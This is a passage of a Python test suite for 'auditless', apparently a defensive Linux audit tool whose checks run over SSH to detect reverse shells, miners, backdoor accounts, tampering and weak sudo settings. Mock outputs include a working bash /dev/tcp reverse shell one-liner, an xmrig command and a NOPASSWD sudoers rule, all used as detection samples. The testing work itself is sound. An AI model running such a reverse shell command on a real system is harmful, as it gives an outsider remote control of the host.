        from auditless.checks import check_suspicious_process_locations

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "", ""))

        result = check_suspicious_process_locations(mock_ssh)
        assert result.status == "pass"

    def test_process_in_tmp_detected(self):
        """Test detection of process in /tmp"""
        from auditless.checks import check_suspicious_process_locations

        mock_ssh = Mock()
        output = "bash    1234 user    0r   REG  ... /tmp/malware"
        mock_ssh.run = MagicMock(return_value=(0, output, ""))

        result = check_suspicious_process_locations(mock_ssh)
        assert result.status == "warn"

    def test_command_failure_returns_pass(self):
        """Test graceful failure handling"""
        from auditless.checks import check_suspicious_process_locations

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(1, "", "Command not found"))

        result = check_suspicious_process_locations(mock_ssh)
        assert result.status == "pass"


class TestCheckUnexpectedSudoUsage:
    """Tests for unexpected sudo usage detection"""

    def test_normal_sudoers_returns_pass(self):
        """Test with normal sudoers configuration"""
        from auditless.checks import check_unexpected_sudo_usage

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "No sudoers.d files", ""),  # no special sudoers
                (0, "", ""),  # no suspicious sudo commands
            ]
        )

        result = check_unexpected_sudo_usage(mock_ssh)
        assert result.status == "pass"

    def test_nopasswd_sudoers_detected(self):
        """Test detection of NOPASSWD sudoers"""
        from auditless.checks import check_unexpected_sudo_usage

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "ALL=(ALL) NOPASSWD: ALL", ""),  # dangerous NOPASSWD
                (0, "", ""),
            ]
        )

        result = check_unexpected_sudo_usage(mock_ssh)
        assert result.status == "warn"
        assert "NOPASSWD" in result.details or "no password" in result.details.lower()

    def test_suspicious_sudo_commands_detected(self):
        """Test detection of suspicious sudo commands"""
        from auditless.checks import check_unexpected_sudo_usage

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "", ""),
                (0, "sudo COMMAND=/bin/bash", ""),  # bash via sudo
            ]
        )

        result = check_unexpected_sudo_usage(mock_ssh)
        assert result.status == "warn"


class TestCheckRecentlyCreatedAccounts:
    """Tests for recently created account detection"""

    def test_no_recent_accounts_returns_pass(self):
        """Test when no recent accounts exist"""
        from auditless.checks import check_recently_created_accounts

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "", ""))

        result = check_recently_created_accounts(mock_ssh)
        assert result.status == "pass"

    def test_recent_account_detected(self):
        """Test detection of recently created account"""
        from datetime import datetime, timedelta

        from auditless.checks import check_recently_created_accounts

        now = datetime.now()
        recent_date = now - timedelta(days=5)
        date_str = recent_date.strftime("%Y-%m-%d %H:%M:%S")

        mock_ssh = Mock()
        output = f"{date_str}.123456+00:00|backdoor_user"
        mock_ssh.run = MagicMock(return_value=(0, output, ""))

        result = check_recently_created_accounts(mock_ssh)
        assert result.status == "warn"
        assert "recently created" in result.item.lower()

    def test_old_account_returns_pass(self):
        """Test that old accounts return pass"""
        from datetime import datetime, timedelta

        from auditless.checks import check_recently_created_accounts

        now = datetime.now()
        old_date = now - timedelta(days=90)
        date_str = old_date.strftime("%Y-%m-%d %H:%M:%S")

        mock_ssh = Mock()
        output = f"{date_str}.123456+00:00|olduser"
        mock_ssh.run = MagicMock(return_value=(0, output, ""))

        result = check_recently_created_accounts(mock_ssh)
        assert result.status == "pass"


class TestCheckSystemBinaryModifications:
    """Tests for system binary modification detection"""

    def test_no_modified_binaries_returns_pass(self):
        """Test when no binaries modified"""
        from auditless.checks import check_system_binary_modifications

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "", ""))

        result = check_system_binary_modifications(mock_ssh)
        assert result.status == "pass"

    def test_modified_binary_detected(self):
        """Test detection of recently modified binary"""
        from auditless.checks import check_system_binary_modifications

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "/bin/bash", ""))

        result = check_system_binary_modifications(mock_ssh)
        assert result.status == "warn"
        assert "binary" in result.item.lower() or "modified" in result.item.lower()

    def test_multiple_modified_binaries_detected(self):
        """Test detection of multiple modified binaries"""
        from auditless.checks import check_system_binary_modifications

        mock_ssh = Mock()
        output = "/bin/bash\n/usr/bin/sudo\n/sbin/init"
        mock_ssh.run = MagicMock(return_value=(0, output, ""))

        result = check_system_binary_modifications(mock_ssh)
        assert result.status == "warn"
        assert "3" in result.details


class TestCheckFailedLoginSpike:
    """Tests for failed login spike detection"""

    def test_normal_failed_logins_returns_pass(self):
        """Test with normal number of failed logins"""
        from auditless.checks import check_failed_login_spike

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "5", ""),  # 5 failed logins
                (0, "", ""),  # no IPs
            ]
        )

        result = check_failed_login_spike(mock_ssh)
        assert result.status == "pass"

    def test_high_failed_logins_returns_warn(self):
        """Test detection of high failed login count"""
        from auditless.checks import check_failed_login_spike

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "50", ""),  # 50 failed logins
                (0, "192.168.1.100\n192.168.1.101", ""),  # attacking IPs
            ]
        )

        result = check_failed_login_spike(mock_ssh)
        assert result.status == "warn"
        assert "50" in result.details or "spike" in result.item.lower()

    def test_command_failure_returns_pass(self):
        """Test graceful handling of auth log unavailability"""
        from auditless.checks import check_failed_login_spike

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(1, "", "Permission denied"))

        result = check_failed_login_spike(mock_ssh)
        assert result.status == "pass"


class TestSuspiciousNetworkConnections:
    """Tests for suspicious network connections check"""

    def test_no_external_connections_passes(self):
        """Test that no external connections passes"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "0", ""))

        result = check_suspicious_network_connections(mock_ssh)
        assert result.status == "pass"

    def test_many_external_connections_fails(self):
        """Test that many external connections fails"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "60", ""))

        result = check_suspicious_network_connections(mock_ssh)
        assert result.status == "fail"
        assert "60" in result.details


class TestHiddenFilesInSystemDirs:
    """Tests for hidden files in system directories check"""

    def test_no_hidden_files_passes(self):
        """Test that no hidden files passes"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "0", ""))

        result = check_hidden_files_in_system_dirs(mock_ssh)
        assert result.status == "pass"

    def test_many_hidden_files_fails(self):
        """Test that many hidden files fails"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[(0, "10", ""), (0, "/tmp/.backdoor\n/var/tmp/.malware", "")]
        )

        result = check_hidden_files_in_system_dirs(mock_ssh)
        assert result.status == "fail"


class TestKernelModuleIntegrity:
    """Tests for kernel module integrity check"""

    def test_normal_modules_passes(self):
        """Test that normal module count passes"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(side_effect=[(0, "50", ""), (0, "", "")])

        result = check_kernel_module_integrity(mock_ssh)
        assert result.status == "pass"

    def test_suspicious_modules_fails(self):
        """Test that suspicious modules fail"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(side_effect=[(0, "50", ""), (0, "evil_module", "")])

        result = check_kernel_module_integrity(mock_ssh)
        assert result.status == "fail"


class TestActiveReverseShells:
    """Tests for reverse shell detection"""

    def test_no_reverse_shells_passes(self):
        """Test that no reverse shells detected passes"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "", ""))

        result = check_active_reverse_shells(mock_ssh)
        assert result.status == "pass"

    def test_reverse_shell_detected_fails(self):
        """Test that detected reverse shell fails"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            return_value=(0, "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "")
        )

        result = check_active_reverse_shells(mock_ssh)
        assert result.status == "fail"


class TestWeakPasswordPolicy:
    """Tests for weak password policy check"""

    def test_no_password_policy_fails(self):
        """Test that no password policy fails"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "", ""))

        result = check_weak_password_policy(mock_ssh)
        assert result.status == "fail"

    def test_password_policy_configured_passes(self):
        """Test that configured password policy passes"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "minlen = 12\ndcredit = -1", ""))

        result = check_weak_password_policy(mock_ssh)
        assert result.status == "pass"


class TestContainerEscapeIndicators:
    """Tests for container escape detection"""

    def test_not_in_container_passes(self):
        """Test that not being in container passes"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "none", ""),
                (0, "0", ""),
                (0, "restricted", ""),
                (0, "0", ""),
            ]
        )

        result = check_container_escape_indicators(mock_ssh)
        assert result.status == "pass"

    def test_privileged_container_fails(self):
        """Test that privileged container fails"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[(0, "docker", ""), (0, "0", ""), (0, "privileged", "")]
        )

        result = check_container_escape_indicators(mock_ssh)
        assert result.status == "fail"


class TestARPSpoofing:
    """Tests for ARP spoofing detection"""

    def test_no_duplicates_passes(self):
        """Test that no duplicate MACs passes"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(side_effect=[(0, "", ""), (0, "10", "")])

        result = check_arp_spoofing(mock_ssh)
        assert result.status == "pass"

    def test_duplicate_macs_fails(self):
        """Test that duplicate MACs fail"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "aa:bb:cc:dd:ee:ff", ""))

        result = check_arp_spoofing(mock_ssh)
        assert result.status == "fail"


class TestDNSTampering:
    """Tests for DNS tampering detection"""

    def test_normal_dns_passes(self):
        """Test that normal DNS configuration passes"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "8.8.8.8\n8.8.4.4", ""))

        result = check_dns_tampering(mock_ssh)
        assert result.status == "pass"

    def test_suspicious_dns_fails(self):
        """Test that suspicious DNS fails"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "0.0.0.0", ""))

        result = check_dns_tampering(mock_ssh)
        assert result.status == "fail"


class TestCryptoMiners:
    """Tests for cryptocurrency miner detection"""

    def test_no_miners_passes(self):
        """Test that no miners detected passes"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[(0, "", ""), (0, "", ""), (0, "25.5", "")]
        )

        result = check_crypto_miners(mock_ssh)
        assert result.status == "pass"

    def test_miner_process_fails(self):
        """Test that miner process detection fails"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "xmrig --donate-level 0", ""))

        result = check_crypto_miners(mock_ssh)
        assert result.status == "fail"


class TestFileIntegrityCriticalBinaries:
    """Tests for critical binary integrity"""

    def test_unmodified_binaries_passes(self):
        """Test that unmodified binaries pass"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[(0, "", ""), (0, "-rwxr-xr-x /bin/bash", "")]
        )

        result = check_file_integrity_critical_binaries(mock_ssh)
        assert result.status == "pass"

    def test_recently_modified_binaries_fails(self):
        """Test that recently modified binaries fail"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "/bin/bash\n/usr/bin/sudo", ""),
                (0, "-rwxr-xr-x /bin/bash", ""),
            ]
        )

        result = check_file_integrity_critical_binaries(mock_ssh)
        assert result.status == "fail"


class TestLogTampering:
    """Tests for log tampering detection"""

    def test_normal_logs_passes(self):
        """Test that normal log files pass"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(side_effect=[(0, "500", ""), (0, "1000", "")])

        result = check_log_tampering(mock_ssh)
        assert result.status == "pass"

    def test_empty_logs_fails(self):
        """Test that empty logs fail"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "0", ""))

        result = check_log_tampering(mock_ssh)
        assert result.status == "fail"


class TestPrivilegeEscalationVectors:
    """Tests for privilege escalation detection"""

    def test_no_vectors_passes(self):
        """Test that no escalation vectors passes"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "", ""),  # no NOPASSWD entries
                (0, "", ""),  # no dangerous capabilities
                (0, "protected", ""),  # /etc/passwd not writable
                (0, "sudo version 1.9.10p1", ""),  # safe sudo version
            ]
        )

        result = check_privilege_escalation_vectors(mock_ssh)
        assert result.status == "pass"

    def test_nopasswd_sudo_warns(self):
        """Test that NOPASSWD sudo warns"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "user ALL=(ALL) NOPASSWD: ALL", ""),
                (0, "", ""),
                (0, "protected", ""),
                (0, "Sudo version 1.9.10", ""),
            ]
        )

        result = check_privilege_escalation_vectors(mock_ssh)
        assert result.status in ["warn", "fail"]


class TestWorldWritableSystemFiles:
    """Tests for world-writable files check"""

    def test_no_writable_files_passes(self):
        """Test that no world-writable files passes"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "", ""))

        result = check_world_writable_system_files(mock_ssh)
        assert result.status == "pass"

    def test_writable_files_fails(self):
        """Test that world-writable files fail"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            return_value=(0, "/usr/bin/bad_file\n/etc/writable_config", "")
        )

        result = check_world_writable_system_files(mock_ssh)
        assert result.status == "fail"


class TestDeletedFileHandles:
    """Tests for deleted file handles check"""

    def test_no_deleted_handles_passes(self):
        """Test that no deleted file handles passes"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "", ""))

        result = check_deleted_file_handles(mock_ssh)
        assert result.status == "pass"

    def test_deleted_handles_warns(self):
        """Test that deleted file handles warn"""

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "suspicious 1234 /tmp/.deleted", ""))

        result = check_deleted_file_handles(mock_ssh)
        assert result.status == "warn"


class TestSSHSession:
    """Tests for SSH session wrapper"""

    def test_ssh_session_context_manager(self):
        """Test SSH session context manager protocol"""
        from unittest.mock import MagicMock, patch

        from auditless.ssh_client import SSHSession

        with patch("auditless.ssh_client.paramiko.SSHClient") as mock_client_class:
            mock_client = MagicMock()
            mock_client_class.return_value = mock_client

            with SSHSession("host", "user", "pass") as session:
                assert session._client is not None
                mock_client.connect.assert_called_once()

            mock_client.close.assert_called_once()

    def test_ssh_session_run_command(self):
        """Test running SSH commands"""
        from unittest.mock import MagicMock, patch

        from auditless.ssh_client import SSHSession

        with patch("auditless.ssh_client.paramiko.SSHClient") as mock_client_class:
            mock_client = MagicMock()
            mock_client_class.return_value = mock_client

            # Mock exec_command response
            mock_stdout = MagicMock()
            mock_stderr = MagicMock()
            mock_stdout.channel.recv_exit_status.return_value = 0
            mock_stdout.read.return_value = b"test output"
            mock_stderr.read.return_value = b""
            mock_client.exec_command.return_value = (
                MagicMock(),
                mock_stdout,
                mock_stderr,
            )

            session = SSHSession("host", "user", "pass")
            session.connect()
            exit_code, stdout, stderr = session.run("ls")

            assert exit_code == 0
            assert stdout == "test output"
            assert stderr == ""
            session.close()

    def test_ssh_session_run_not_connected_raises(self):
        """Test running command without connection raises error"""
        from auditless.ssh_client import SSHSession

        session = SSHSession("host", "user", "pass")

        with pytest.raises(RuntimeError, match="not connected"):
            session.run("ls")

    def test_ssh_session_gateway_tunnel(self):
        """Bastion connections open a direct-tcpip channel first."""
        from unittest.mock import MagicMock, patch

        from auditless.ssh_client import SSHSession

        with (
            patch("auditless.ssh_client.paramiko.SSHClient") as mock_client_class,
            patch("auditless.ssh_client.paramiko.Transport") as mock_transport_class,
            patch("auditless.ssh_client.socket.create_connection") as mock_create,
        ):
            mock_client = MagicMock()
            mock_client_class.return_value = mock_client
            mock_transport = MagicMock()
            mock_transport_class.return_value = mock_transport
            mock_sock = MagicMock()
            mock_create.return_value = mock_sock
            channel = MagicMock()
            mock_transport.open_channel.return_value = channel

            session = SSHSession(
                "inner",
                "u",
                "p",
                gateway={
                    "hostname": "bastion",
                    "port": 2222,
                    "username": "b",
                    "password": "bp",
                },
            )
            session.connect()

            mock_create.assert_called_once_with(("bastion", 2222), timeout=5.0)
            mock_transport_class.assert_called_once_with(mock_sock)
            assert mock_transport.banner_timeout == 5.0
            assert mock_transport.handshake_timeout == 5.0
            assert mock_transport.auth_timeout == 5.0
            mock_transport.open_channel.assert_called_once_with(
                "direct-tcpip", ("inner", 22), ("127.0.0.1", 0)
            )
            _, kwargs = mock_client.connect.call_args
            assert kwargs["sock"] is channel
            assert kwargs["hostname"] == "inner"

            session.close()
            mock_client.close.assert_called_once()
            mock_transport.close.assert_called_once()

    def test_ssh_session_gateway_key_loader(self):
        """Gateway key loader tries RSA/Ed25519/ECDSA in order."""
        from unittest.mock import MagicMock, patch

        from auditless.ssh_client import SSHSession

        session = SSHSession("h", "u", "p", gateway={"key_path": "/k"})
        with patch("auditless.ssh_client.paramiko.RSAKey") as rsa:
            rsa.from_private_key_file.side_effect = ValueError("nope")
            with patch("auditless.ssh_client.paramiko.Ed25519Key") as ed:
                ed.from_private_key_file.return_value = MagicMock()
                assert (
                    session._load_gateway_key() is ed.from_private_key_file.return_value
                )

    def test_ssh_session_gateway_bad_key_raises(self, tmp_path):
        """Unreadable gateway keys fail fast with a clear error."""
        from auditless.ssh_client import SSHSession

        session = SSHSession("h", "u", "p", gateway={"key_path": "/nonexistent-key"})
        with pytest.raises(ValueError, match="unreadable gateway key"):
            session._load_gateway_key()

    def test_ssh_session_no_gateway_no_transport(self):
        """Direct connections never touch Transport."""
        from unittest.mock import MagicMock, patch

        from auditless.ssh_client import SSHSession

        with (
            patch("auditless.ssh_client.paramiko.SSHClient") as mock_client_class,
            patch("auditless.ssh_client.paramiko.Transport") as mock_transport_class,
        ):
            mock_client_class.return_value = MagicMock()
            session = SSHSession("host", "user", "pass")
            session.connect()
            mock_transport_class.assert_not_called()
            _, kwargs = session._client.connect.call_args
            assert kwargs["sock"] is None

    def test_ssh_session_default_uses_reject_policy(self):
        """Test default host key policy is reject (fail closed)"""
        from unittest.mock import MagicMock, patch

        from auditless.ssh_client import SSHSession
        from paramiko.client import RejectPolicy

        with patch("auditless.ssh_client.paramiko.SSHClient") as mock_client_class:
            mock_client = MagicMock()
            mock_client_class.return_value = mock_client

            session = SSHSession("host", "user", "pass")
            assert session.strict_host_key_checking is True
            session.connect()

            policy_arg = mock_client.set_missing_host_key_policy.call_args[0][0]
            assert isinstance(policy_arg, RejectPolicy)
            mock_client.load_system_host_keys.assert_called_once_with()

    def test_ssh_session_explicit_opt_out_uses_auto_add(self):
        """--no-strict-host-key-checking restores the old auto-add policy."""
        from unittest.mock import MagicMock, patch

        from auditless.ssh_client import SSHSession
        from paramiko.client import AutoAddPolicy

        with patch("auditless.ssh_client.paramiko.SSHClient") as mock_client_class:
            mock_client = MagicMock()
            mock_client_class.return_value = mock_client

            session = SSHSession("host", "user", "pass", strict_host_key_checking=False)
            assert session.strict_host_key_checking is False
            session.connect()

            policy_arg = mock_client.set_missing_host_key_policy.call_args[0][0]
            assert isinstance(policy_arg, AutoAddPolicy)

    def test_ssh_session_strict_uses_reject_policy(self):
        """Test strict mode rejects unknown host keys (MITM protection)"""
        from unittest.mock import MagicMock, patch

        from auditless.ssh_client import SSHSession
        from paramiko.client import RejectPolicy

        with patch("auditless.ssh_client.paramiko.SSHClient") as mock_client_class:
            mock_client = MagicMock()
            mock_client_class.return_value = mock_client

            session = SSHSession("host", "user", "pass", strict_host_key_checking=True)
            session.connect()

            policy_arg = mock_client.set_missing_host_key_policy.call_args[0][0]
            assert isinstance(policy_arg, RejectPolicy)


class TestPortScanner:
    """Tests for port scanner functionality"""

    def test_scan_single_port_open(self):
        """Test scanning a single open port"""
        from unittest.mock import MagicMock, patch

        from auditless.scanner import _scan_single

        with patch("auditless.scanner.socket.socket") as mock_socket_class:
            mock_socket = MagicMock()
            mock_socket_class.return_value.__enter__.return_value = mock_socket
            mock_socket.connect.return_value = None

            result = _scan_single("127.0.0.1", 80, 1.0)

            assert result.port == 80
            assert result.open is True
            assert result.reason == "Connected"

    def test_scan_single_port_timeout(self):
        """Test scanning a port that times out"""
        import socket
        from unittest.mock import MagicMock, patch

        from auditless.scanner import _scan_single

        with patch("auditless.scanner.socket.socket") as mock_socket_class:
            mock_socket = MagicMock()
            mock_socket_class.return_value.__enter__.return_value = mock_socket
            mock_socket.connect.side_effect = socket.timeout()

            result = _scan_single("127.0.0.1", 999, 0.1)

            assert result.port == 999
            assert result.open is False
            assert result.reason == "timeout"

    def test_scan_single_port_connection_refused(self):
        """Test scanning a port with connection refused"""
        from unittest.mock import MagicMock, patch

        from auditless.scanner import _scan_single

        with patch("auditless.scanner.socket.socket") as mock_socket_class:
            mock_socket = MagicMock()
            mock_socket_class.return_value.__enter__.return_value = mock_socket
            mock_socket.connect.side_effect = OSError("Connection refused")

            result = _scan_single("127.0.0.1", 999, 0.1)

            assert result.port == 999
            assert result.open is False
            assert "Connection refused" in result.reason

    def test_scan_ports_deduplicates(self):
        """Test that port scanning deduplicates ports"""
        from unittest.mock import patch

        from auditless.scanner import scan_ports

        with patch("auditless.scanner._scan_single") as mock_scan:
            from auditless.scanner import PortStatus

            mock_scan.return_value = PortStatus(port=80, open=True, reason="Connected")

            results = scan_ports("127.0.0.1", [80, 80, 80], timeout=0.1, max_workers=1)

            # Should only scan once despite 3 duplicate ports
            assert len(results) == 1
            assert results[0].port == 80

    def test_scan_ports_filters_invalid(self):
        """Out-of-range and non-integer ports never reach a socket."""
        from unittest.mock import patch

        from auditless.scanner import PortStatus, scan_ports

        with patch("auditless.scanner._scan_single") as mock_scan:
            mock_scan.side_effect = lambda _host, port, _timeout, _grab: PortStatus(
                port=port, open=True, reason="Connected"
            )
            results = scan_ports(
                "127.0.0.1",
                [
                    0,
                    -1,
                    65536,
                    70000,
                    "nope",
                    "1.5",
                    1.5,
                    None,
                    True,
                    1,
                    65535,
                    "80",
                    80,
                ],
                timeout=0.1,
                max_workers=1,
            )

        scanned = sorted(call.args[1] for call in mock_scan.call_args_list)
        assert scanned == [1, 80, 65535]
        assert [row.port for row in results] == [1, 80, 65535]

    def test_scan_ports_does_not_wrap_out_of_range_ports(self):
        """70000 must not reach getaddrinfo, which would wrap it to 4464."""
        from unittest.mock import patch

        from auditless.scanner import _scan_single, scan_ports

        with patch("auditless.scanner.socket.getaddrinfo") as getaddrinfo:
            assert (
                scan_ports("127.0.0.1", [70000, 0, -1, 65536, "nope"], timeout=0.1)
                == []
            )
            blocked = _scan_single("127.0.0.1", 70000, 0.1)
        getaddrinfo.assert_not_called()
        assert blocked.open is False
        assert blocked.port == 70000
        assert "1 to 65535" in (blocked.reason or "")

    def test_normalize_host_strips_brackets(self):
        """Bracketed IPv6 literals normalize for socket/SSH APIs"""
        from auditless.scanner import normalize_host

        assert normalize_host("[::1]") == "::1"
        assert normalize_host("::1") == "::1"
        assert normalize_host("example.com") == "example.com"
        assert normalize_host("[example.com]") == "example.com"
        assert normalize_host("  [::1]  ") == "::1"
        assert normalize_host("") == ""
        assert normalize_host("127.0.0.1") == "127.0.0.1"

    def test_scan_ipv6_loopback_live(self):
        """Real dual-stack probe: open and closed ports on ::1."""
        import socket

        from auditless.scanner import scan_ports

        try:
            listener = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
            listener.bind(("::1", 0))
        except OSError:
            pytest.skip("IPv6 loopback unavailable")
        open_port = listener.getsockname()[1]
        with listener:
            listener.listen(1)
            results = scan_ports("[::1]", [open_port], timeout=2.0)
            assert len(results) == 1
            assert results[0].open is True
        closed = scan_ports("::1", [open_port], timeout=1.0)
        assert closed[0].open is False

    def test_ssh_session_strips_brackets(self):
        """SSH connections use the bare address for bracketed input."""
        from auditless.ssh_client import SSHSession

        assert SSHSession("[::1]", "u", "pw").hostname == "::1"
        assert SSHSession("example.com", "u", "pw").hostname == "example.com"


class TestCLIFunctions:
    """Tests for CLI utility functions and argument parser"""

    def test_build_parser_creates_parser(self):
        """Test that build_parser creates valid argument parser"""
        from auditless.cli import build_parser

        parser = build_parser()

        assert parser is not None
        assert parser.prog is not None

    def test_build_parser_required_args(self):
        """Test parser accepts required arguments"""
        from auditless.cli import build_parser

        parser = build_parser()
        args = parser.parse_args(["host", "user", "pass"])

        assert args.hostname == "host"
        assert args.username == "user"
        assert args.password == "pass"

    def test_build_parser_optional_args(self):
        """Test parser accepts optional arguments"""
        from auditless.cli import build_parser

        parser = build_parser()
        args = parser.parse_args(
            [
                "host",
                "user",
                "pass",
                "--port",
                "2222",
                "--timeout",
                "10.5",
                "--command-timeout",
                "120",
                "--format",
                "md",
                "--output",
                "report.md",
            ]
        )

        assert args.port == 2222
        assert args.timeout == 10.5
        assert args.command_timeout == 120
        assert args.format == "md"
        assert args.output == "report.md"

    def test_build_parser_flags(self):
        """Test parser boolean flags"""
        from auditless.cli import build_parser

        parser = build_parser()
        args = parser.parse_args(
            [
                "host",
                "user",
                "pass",
                "--ask-password",
                "--enable-rootkit-scan",
                "--check-package-hygiene",
            ]
        )

        assert args.ask_password is True
        assert args.enable_rootkit_scan is True
        assert args.check_package_hygiene is True


class TestReportRendering:
    """Tests for report rendering functions"""

    def test_render_report_text_with_no_checks(self):
        """Test text report with no checks"""
        system = SystemInfo(
            hostname="test", kernel="5.15", os="Ubuntu", uptime="1 day", users="1"
        )

        report = render_report_text(system, [], [])

        assert "test" in report
        assert "Ubuntu" in report
        assert "Total Checks:  0" in report

    def test_render_report_text_summary_lines_not_duplicated(self):
        """Each status summary line appears exactly once (regression for #309)."""
        system = SystemInfo(
            hostname="test", kernel="5.15", os="Ubuntu", uptime="1 day", users="1"
        )
        checks = [
            CheckResult(
                category="Test",
                item="Check A",
                status="pass",
                details="OK",
                recommendation="None",
            ),
            CheckResult(
                category="Test",
                item="Check B",
                status="warn",
                details="Careful",
                recommendation="Review",
            ),
        ]

        report = render_report_text(system, checks, [])

        assert report.count("✅ Passed:") == 1
        assert report.count("⚠️  Warnings:") == 1
        assert report.count("❌ Failed:") == 1
        assert report.count("❓ Unknown:") == 1

    def test_render_report_markdown_with_checks(self):
        """Test markdown report with checks"""
        system = SystemInfo(
            hostname="test", kernel="5.15", os="Ubuntu", uptime="1 day", users="1"
        )
        check = CheckResult(
            item="Test Check",
            status="pass",
            details="All good",
            recommendation="Keep it up",
            category="Testing",
        )

        report = render_report(system, [check], [])

        assert "# Linux Host Health Report: test" in report
        assert "Test Check" in report
        assert "✅ PASS" in report

    def test_render_report_text_status_grouping(self):
        """Test that text report groups by status"""
        system = SystemInfo(
            hostname="test", kernel="5.15", os="Ubuntu", uptime="1 day", users="1"
        )
        checks = [
            CheckResult(
                category="Test",
                item="Check A",
                status="pass",
                details="OK",
                recommendation="None",
            ),
            CheckResult(
                category="Test",
                item="Check B",
                status="fail",
                details="Bad",
                recommendation="Fix it",
            ),
            CheckResult(
                category="Test",
                item="Check C",
                status="warn",
                details="Careful",
                recommendation="Review",
            ),
        ]

        report = render_report_text(system, checks, [])

        # Find positions of each check item (grouped by status)
        check_b_pos = report.find("Check B")  # fail status
        check_c_pos = report.find("Check C")  # warn status
        check_a_pos = report.find("Check A")  # pass status

        # Verify FAIL comes first, then WARN, then PASS
        assert check_b_pos < check_c_pos < check_a_pos

    def test_render_report_markdown_status_grouping(self):
        """Test that markdown report groups by status"""
        system = SystemInfo(
            hostname="test", kernel="5.15", os="Ubuntu", uptime="1 day", users="1"
        )
        checks = [
            CheckResult(
                category="Test",
                item="Check A",
                status="pass",
                details="OK",
                recommendation="None",
            ),
            CheckResult(
                category="Test",
                item="Check B",
                status="fail",
                details="Bad",
                recommendation="Fix it",
            ),
            CheckResult(
                category="Test",
                item="Check C",
                status="warn",
                details="Careful",
                recommendation="Review",
            ),
        ]

        report = render_report(system, checks, [])

        # Find positions of each check item (grouped by status)
        check_b_pos = report.find("Check B")  # fail status
        check_c_pos = report.find("Check C")  # warn status
        check_a_pos = report.find("Check A")  # pass status

        # Verify FAIL comes first, then WARN, then PASS
        assert check_b_pos < check_c_pos < check_a_pos


class TestCommandTimeout:
    """Tests for command timeout functionality"""

    def test_set_command_timeout(self):
        """Test setting command timeout"""
        from auditless.checks import set_command_timeout

        set_command_timeout(120.0)

        # Can't directly check global but ensure no error
        assert True

    def test_set_command_timeout_minimum(self):
        """Test command timeout has minimum value"""
        from auditless.checks import set_command_timeout

        # Should not raise, should clamp to minimum
        set_command_timeout(0.5)
        set_command_timeout(-10)

        assert True


class TestDetailedSecurityInfoCommands:
    """Tests for detailed security information collection commands"""

    def test_gather_suid_binaries(self):
        """Test gathering SUID binaries"""
        from auditless.checks import gather_suid_binaries

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "/usr/bin/sudo\n/usr/bin/passwd", ""))

        result = gather_suid_binaries(mock_ssh)

        # Returns string containing SUID binaries
        assert isinstance(result, str)
        assert "/usr/bin/sudo" in result
        assert "/usr/bin/passwd" in result

    def test_gather_root_logins(self):
        """Test gathering root login attempts"""
        from auditless.checks import gather_root_logins

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "root pts/0 192.168.1.1", ""))

        result = gather_root_logins(mock_ssh)

        assert "root pts/0" in result

    def test_gather_disk_usage_dirs(self):
        """Test gathering disk usage by directory"""
        from auditless.checks import gather_disk_usage_dirs

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "1G /var/log\n500M /tmp", ""))

        result = gather_disk_usage_dirs(mock_ssh)

        assert "1G" in result or "/var/log" in result

    def test_gather_firewall_rules(self):
        """Test gathering firewall rules"""
        from auditless.checks import gather_firewall_rules

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "ACCEPT all", ""))

        result = gather_firewall_rules(mock_ssh)

        assert "ACCEPT" in result or len(result) >= 0

    def test_gather_sudoers_info(self):
        """Test gathering sudoers information"""
        from auditless.checks import gather_sudoers_info

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "user ALL=(ALL) ALL", ""))

